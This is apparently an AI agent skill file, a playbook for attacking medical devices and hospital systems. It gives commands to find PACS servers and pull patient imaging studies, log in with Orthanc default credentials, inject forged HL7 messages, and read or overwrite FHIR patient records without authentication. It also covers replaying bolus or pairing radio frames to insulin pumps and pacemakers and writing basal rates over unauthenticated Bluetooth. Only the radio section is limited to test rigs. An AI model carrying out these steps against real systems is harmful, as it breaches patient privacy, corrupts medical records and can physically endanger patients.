---
name: medical-rf
description: Pacemaker/pump RF, DICOM/PACS, HL7/FHIR abuse
---

# Medical device and health systems

## DICOM / PACS

- Find: `nmap -p 104,111,2762,4242,8080 <range>`; `dicom-echo` from
  `pydicom`/`dcmtk` (`echoscu -aet ANY-SCP -aec <ae> <host> 104`).
- Enumerate studies: `findscu -S -aet ANY <host> 104 -k "(0008,0020)="`
  with wildcard, list patient names and study UIDs; then `movescu`/`getscu`
  to fetch the objects.
- Web PACS (Orthanc/OHIF): default `orthanc`/`orthanc`; the REST API
  (`/studies`, `/patients`) is often open on :8042.

## HL7 / FHIR

- MLLP: port 2575; send an unsolicited message:
  `MSH|^~\&|A|A|B|B|20240101||ADT^A01|1|P|2.5` then `PID|1||12345`.
  Servers that do not check the sender write it.
- FHIR REST: `/Patient`, `/Observation`; try GET on an ID without auth,
  `_search` params to dump, and `PUT` to overwrite a record.

## Device RF (research rigs only)

- Many pumps/CGM/pacemaker programmers use 433 MHz or BLE: capture
  with an SDR + `rtl_433` / BLE sniffer; replay a pairing or bolus frame
  to a test device on the bench.
- BLE GATT: `gatttool`/`bleak` read all characteristics; look for a
  "write" characteristic without auth (e.g. basal rate).

## Output

Protocol, the record or frame you read/wrote, and what changed.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Tools this skill names: `read`, `write`, `list`, `fetch`.
- Data from the network taints the session (fetch, web_search, web_extract,
  browser): exec calls ask for approval afterwards, even in auto.
- Writes inside the workspace run directly; writes outside it and to engine-
  owned files ask first.
- Done means the Output section above is filled from real command output, not
  summarised.
